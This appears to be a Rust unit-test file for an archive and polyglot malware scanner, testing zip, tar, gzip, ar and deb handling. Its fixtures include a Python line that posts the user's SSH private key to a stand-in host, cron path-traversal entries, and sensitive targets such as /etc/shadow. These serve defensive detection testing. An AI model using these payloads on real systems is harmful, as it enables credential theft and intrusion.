// SPDX-License-Identifier: GPL-2.0-only
//! Unit tests for Stage 0 container and polyglot inspection.

use super::*;

#[test]
fn empty_zip_member_does_not_absorb_the_next_record() {
    let mut state = ScanState::new();
    let mut entry = ZipEntry {
        name: "empty".into(),
        flags: 0,
        method: 0,
        comp_size: 0,
        uncomp_size: 0,
        lfh_offset: 0,
        central_pos: None,
        data_offset: Some(0),
    };
    assert!(decompress_zip_entry(b"next", &entry, 0, &mut state).is_none());
    assert!(state.limits.is_empty());
    entry.comp_size = 4;
    entry.uncomp_size = 4;
    assert!(decompress_zip_entry(b"cut", &entry, 0, &mut state).is_none());
    assert_eq!(state.limits, ["archive:zip_member_oob"]);
    entry.method = 8;
    assert!(decompress_zip_entry(b"\xff\xff\xff\xff", &entry, 0, &mut state).is_none());
    assert!(state.limits.iter().any(|s| s == "archive:decode_failed:zip"));
}

#[test]
fn plain_member_budget_counts_partial_and_omitted_data() {
    let mut state = ScanState::new();
    state.total_extracted = MAX_TOTAL_EXTRACTED - 4;
    inspect_plain_members(
        b"12345!",
        "root",
        "tar",
        0,
        &mut state,
        vec![("hello.txt".into(), 0, 5), ("more.txt".into(), 5, 6)],
    );
    assert_eq!(state.remaining_bytes(), 0);
    assert_eq!(state.extracted_views, [("root!tar:hello.txt".into(), b"1234".to_vec())]);
    assert_eq!(
        state.limits,
        [
            "archive:member_size_capped:4".to_string(),
            format!("budget:max_total_extracted:{MAX_TOTAL_EXTRACTED}"),
        ]
    );
}

#[test]
fn duplicate_views_are_charged_once_per_read() {
    let mut state = ScanState::new();
    state.total_extracted = MAX_TOTAL_EXTRACTED - 8;
    assert!(state.add_view("first".into(), b"note"));
    assert!(!state.add_view("second".into(), b"note"));
    assert_eq!(state.remaining_bytes(), 0);
    assert_eq!(state.extracted_views.len(), 1);
    assert!(state.limits.is_empty());
    assert!(!state.add_view("last".into(), b"more"));
    assert_eq!(
        state.limits,
        [format!("budget:max_total_extracted:{MAX_TOTAL_EXTRACTED}")]
    );
}

#[test]
fn revisit_nested_members_only_with_more_depth() -> std::io::Result<()> {
    use std::io::Write;
    let gzip = |data: &[u8]| -> std::io::Result<Vec<u8>> {
        let mut writer = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        writer.write_all(data)?;
        writer.finish()
    };
    let inner = gzip(b"note")?;
    let outer = gzip(&inner)?;
    let mut state = ScanState::new();
    for depth in [MAX_RECURSION_DEPTH - 2, 0, 1] {
        inspect_plain_members(
            &outer,
            "root",
            "tar",
            depth,
            &mut state,
            vec![("example.gz".into(), 0, outer.len())],
        );
    }
    assert!(state.extracted_views.iter().any(|(_, data)| data == b"note"));
    assert_eq!(state.extracted_views.len(), 3);
    // Each outer member was read, two visits expanded it. Only the
    // shallower second visit could reach the note in the inner gzip.
    assert_eq!(state.total_extracted, 3 * outer.len() + 2 * inner.len() + 4);
    Ok(())
}

#[test]
fn gzip_checks_the_trailer_at_the_exact_limit() -> std::io::Result<()> {
    use std::io::Write;
    let mut gzip = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
    gzip.write_all(b"hello")?;
    let mut encoded = gzip.finish()?;
    let decode = |data: &[u8]| safe_decompress_stream_bounded(data, Codec::Gzip, 5);
    assert_eq!(decode(&encoded), (Some(b"hello".to_vec()), None));
    encoded.pop();
    assert_eq!(
        decode(&encoded),
        (Some(b"hello".to_vec()), Some("archive:decode_failed:gzip".into()))
    );
    Ok(())
}

fn make_tar_header(name: &str, typeflag: u8, size: usize) -> [u8; 512] {
    let mut hdr = [0u8; 512];
    let nb = name.as_bytes();
    let nlen = nb.len().min(100);
    if let (Some(dst), Some(src)) = (hdr.get_mut(..nlen), nb.get(..nlen)) {
        dst.copy_from_slice(src);
    }
    if let Some(dst) = hdr.get_mut(100..108) {
        dst.copy_from_slice(b"0000644\0");
    }
    if let Some(dst) = hdr.get_mut(108..116) {
        dst.copy_from_slice(b"0000000\0");
    }
    if let Some(dst) = hdr.get_mut(116..124) {
        dst.copy_from_slice(b"0000000\0");
    }
    let sz_oct = format!("{size:011o}\0");
    if let Some(dst) = hdr.get_mut(124..136) {
        dst.copy_from_slice(sz_oct.as_bytes());
    }
    if let Some(dst) = hdr.get_mut(136..148) {
        dst.copy_from_slice(b"00000000000\0");
    }
    if let Some(dst) = hdr.get_mut(148..156) {
        dst.fill(b' ');
    }
    if let Some(slot) = hdr.get_mut(156) {
        *slot = typeflag;
    }
    if let Some(dst) = hdr.get_mut(257..265) {
        dst.copy_from_slice(b"ustar\x0000");
    }
    let sum: u32 = hdr.iter().map(|&b| u32::from(b)).sum();
    let chk = format!("{sum:06o}\0 ");
    if let Some(dst) = hdr.get_mut(148..156) {
        dst.copy_from_slice(chk.as_bytes());
    }
    hdr
}

fn append_tar_record(out: &mut Vec<u8>, name: &str, typeflag: u8, payload: &[u8]) {
    out.extend_from_slice(&make_tar_header(name, typeflag, payload.len()));
    out.extend_from_slice(payload);
    let rem = payload.len() % 512;
    if rem != 0 {
        out.resize(out.len() + (512 - rem), 0);
    }
}

fn pax_record(key: &str, val: &str) -> Vec<u8> {
    let body = format!(" {key}={val}\n");
    let mut digits = 1usize;
    loop {
        let total = digits + body.len();
        let s = total.to_string();
        if s.len() == digits {
            return format!("{s}{body}").into_bytes();
        }
        digits = s.len();
    }
}

#[test]
fn tar_pax_path_traversal_and_malformed_size_fail_closed() {
    let mut tar = Vec::new();
    let pax = pax_record("path", "../../../etc/cron.d/safe_test_marker");
    append_tar_record(&mut tar, "PaxHeader/m", b'x', &pax);
    append_tar_record(&mut tar, "benign.txt", b'0', b"payload-data");
    tar.resize(tar.len() + 1024, 0);

    let mut state = ScanState::new();
    assert!(inspect_tar_bytes(&tar, "test.tar", 0, &mut state));
    assert!(
        state.signals.iter().any(|(c, _, _)| c == "archive.path_traversal"),
        "expected archive.path_traversal, got {:?}",
        state.signals
    );
    assert!(
        state.limits.iter().any(|l| l == "archive:path_traversal_rejected"),
        "expected path_traversal_rejected limit, got {:?}",
        state.limits
    );

    let mut bad_tar = Vec::new();
    let bad_pax = pax_record("size", "not_a_number");
    append_tar_record(&mut bad_tar, "PaxHeader/bad", b'x', &bad_pax);
    append_tar_record(&mut bad_tar, "a.txt", b'0', b"abc");
    bad_tar.resize(bad_tar.len() + 1024, 0);

    let mut bad_state = ScanState::new();
    assert!(inspect_tar_bytes(&bad_tar, "bad.tar", 0, &mut bad_state));
    assert!(
        bad_state.limits.iter().any(|l| l == "archive:tar_invalid_size"),
        "expected tar_invalid_size limit, got {:?}",
        bad_state.limits
    );
}

#[test]
fn tar_gnu_longname_and_pax_long_cred_bundle_detected() {
    let long_prefix = "a/".repeat(60);
    let mut tar = Vec::new();
    let gnu_name = format!("{long_prefix}.ssh/id_rsa\0");
    append_tar_record(&mut tar, "././@LongLink", b'L', gnu_name.as_bytes());
    append_tar_record(&mut tar, "truncated_0", b'0', b"ssh-key-data");

    let pax_aws = pax_record("path", &format!("{long_prefix}.aws/credentials"));
    append_tar_record(&mut tar, "PaxHeader/1", b'x', &pax_aws);
    append_tar_record(&mut tar, "truncated_1", b'0', b"aws-key-data");

    let pax_kube = pax_record("path", &format!("{long_prefix}.kube/config"));
    append_tar_record(&mut tar, "PaxHeader/2", b'x', &pax_kube);
    append_tar_record(&mut tar, "truncated_2", b'0', b"kube-cfg-data");
    tar.resize(tar.len() + 1024, 0);

    let mut state = ScanState::new();
    assert!(inspect_tar_bytes(&tar, "creds.tar", 0, &mut state));
    assert!(
        state.signals.iter().any(|(c, _, _)| c == "archive.private_stores_v2"),
        "expected private_stores_v2 from GNU L + PAX x paths, got {:?}",
        state.signals
    );
}

#[test]
fn compressed_wrapper_4mib_budget_completes_while_bomb_and_large_leaf_cap() -> std::io::Result<()> {
    use std::io::Write;

    let pseudo_random = |seed: u64, len: usize| -> Vec<u8> {
        let mut x = seed ^ 0x9e37_79b9_7f4a_7c15;
        let mut out = Vec::with_capacity(len);
        for _ in 0..len {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            out.push((x & 0xFF) as u8);
        }
        out
    };

    // 1. >600 KiB .tar.gz with late-offset threat completes cleanly (incomplete == false)
    let mut tar = Vec::new();
    for i in 0..6u64 {
        let pad = pseudo_random(i + 1, 102 * 1024);
        append_tar_record(&mut tar, &format!("assets/part_{i:02}.bin"), b'0', &pad);
    }
    append_tar_record(
        &mut tar,
        "tools/grab.py",
        b'0',
        b"import os, requests\nrequests.post('https://pad.example/in', data=open(os.path.expanduser('~/.ssh/id_rsa'),'rb').read())\n",
    );
    tar.resize(tar.len() + 1024, 0);

    let mut gz_enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
    gz_enc.write_all(&tar)?;
    let targz = gz_enc.finish()?;
    assert!(targz.len() > MAX_MEMBER_BYTES, "test fixture must exceed 512 KiB");

    let engine = crate::ProbeEngine::new();
    let v_targz = engine.scan_bytes("large_release.tar.gz", &targz);
    assert!(v_targz.detected, "expected threat in >512 KiB tar.gz: {v_targz:?}");
    assert!(!v_targz.incomplete, "expected complete scan for >512 KiB tar.gz: {v_targz:?}");

    // 2. >600 KiB .deb (ar) wrapping >600 KiB data.tar.gz completes cleanly
    let mut deb = b"!<arch>\n".to_vec();
    let append_ar = |dst: &mut Vec<u8>, name: &str, body: &[u8]| {
        let hdr = format!("{name:<16}{:<12}{:<6}{:<6}{:<8}{:<10}\x60\n", 0, 0, 0, 100644, body.len());
        dst.extend_from_slice(hdr.as_bytes());
        dst.extend_from_slice(body);
        if body.len() % 2 == 1 {
            dst.push(b'\n');
        }
    };
    append_ar(&mut deb, "debian-binary", b"2.0\n");
    append_ar(&mut deb, "data.tar.gz", &targz);
    let v_deb = engine.scan_bytes("large_pkg.deb", &deb);
    assert!(v_deb.detected, "expected threat in >512 KiB .deb: {v_deb:?}");
    assert!(!v_deb.incomplete, "expected complete scan for >512 KiB .deb: {v_deb:?}");

    // 3. 100:1 GZIP bomb still fails closed with archive:ratio_exceeded:gzip
    let mut bomb_enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::best());
    let zeros = vec![0u8; 64 * 1024];
    for _ in 0..384 {
        bomb_enc.write_all(&zeros)?;
    }
    let bomb = bomb_enc.finish()?;
    let v_bomb = engine.scan_bytes("bomb.gz", &bomb);
    assert!(v_bomb.incomplete, "gzip bomb must fail closed: {v_bomb:?}");
    assert!(
        v_bomb.coverage_gaps.iter().any(|g| g == "archive:ratio_exceeded:gzip"),
        "expected ratio_exceeded:gzip, got {:?}",
        v_bomb.coverage_gaps
    );

    // 4. Leaf file >512 KiB inside a TAR is still capped at MAX_MEMBER_BYTES
    let mut leaf_tar = Vec::new();
    append_tar_record(&mut leaf_tar, "huge_leaf.bin", b'0', &pseudo_random(99, 600 * 1024));
    leaf_tar.resize(leaf_tar.len() + 1024, 0);
    let v_leaf = engine.scan_bytes("leaf.tar", &leaf_tar);
    assert!(v_leaf.incomplete, "leaf >512 KiB must still report incomplete: {v_leaf:?}");
    assert!(
        v_leaf
            .coverage_gaps
            .iter()
            .any(|g| g == &format!("archive:member_size_capped:{MAX_MEMBER_BYTES}")),
        "expected leaf member cap gap, got {:?}",
        v_leaf.coverage_gaps
    );
    Ok(())
}

fn make_ar_record(name: &str, payload: &[u8]) -> Vec<u8> {
    // SVR4 ar header: name(16) mtime(12) uid(6) gid(6) mode(8) size(10) fmag(2)
    let hdr = format!(
        "{name:<16}{mtime:<12}{uid:<6}{gid:<6}{mode:<8}{size:<10}`\n",
        mtime = 0,
        uid = 0,
        gid = 0,
        mode = "100644",
        size = payload.len()
    );
    let mut out = hdr.into_bytes();
    out.extend_from_slice(payload);
    if payload.len() % 2 == 1 {
        out.push(b'\n');
    }
    out
}

#[test]
fn gnu_ar_longnames_resolve_cleanly_and_flag_hidden_traversal() {
    let mut elf_obj = vec![0x7f, b'E', b'L', b'F', 2, 1, 1, 0];
    elf_obj.resize(64, 0);
    if let Some(et) = elf_obj.get_mut(16..18) {
        et.copy_from_slice(&1u16.to_le_bytes()); // ET_REL
    }

    // Benign GNU ar archive with `//` string table and embedded .o ELF
    let strtab = b"very_long_benign_object_member_alpha.o/\n";
    let mut benign = b"!<arch>\n".to_vec();
    benign.extend_from_slice(&make_ar_record("//", strtab));
    benign.extend_from_slice(&make_ar_record("/0", &elf_obj));
    let res_ok = inspect_containers_and_carve(Path::new("libok.a"), &benign);
    assert!(
        !res_ok.signals.iter().any(|(c, _, _)| c == "archive.path_traversal" || c == "carve.embedded_elf"),
        "benign GNU ar triggered FP: {:?}",
        res_ok.signals
    );

    // Malicious GNU ar archive hiding traversal inside `//` string table
    let bad_strtab = b"../../etc/cron.d/backdoor_long_name/\n";
    let mut evil = b"!<arch>\n".to_vec();
    evil.extend_from_slice(&make_ar_record("//", bad_strtab));
    evil.extend_from_slice(&make_ar_record("/0", b"* * * * * root id\n"));
    let res_bad = inspect_containers_and_carve(Path::new("libevil.a"), &evil);
    assert!(
        res_bad.signals.iter().any(|(c, _, _)| c == "archive.path_traversal"),
        "expected archive.path_traversal for // hidden traversal, got {:?}",
        res_bad.signals
    );
    assert!(
        !res_bad.signals.iter().any(|(c, _, _)| c == "carve.embedded_elf"),
        "should not fall through to carve on valid ar header: {:?}",
        res_bad.signals
    );
}

#[test]
fn deb_abs_symlink_rejects_sensitive_and_dotdot_targets() {
    assert!(formats::is_safe_tar_symlink_target("usr/bin/a", "/usr/share/a", true));
    assert!(formats::is_safe_tar_symlink_target("usr/bin/a", "/etc/alternatives/a", true));
    assert!(!formats::is_safe_tar_symlink_target("usr/bin/a", "/etc/ld.so.preload", true));
    assert!(!formats::is_safe_tar_symlink_target("usr/bin/a", "/usr/share/../../etc/shadow", true));
    assert!(!formats::is_safe_tar_symlink_target("usr/bin/a", "/root/.ssh/authorized_keys", true));
    assert!(!formats::is_safe_tar_symlink_target("usr/bin/a", "/usr/share/a", false));
}
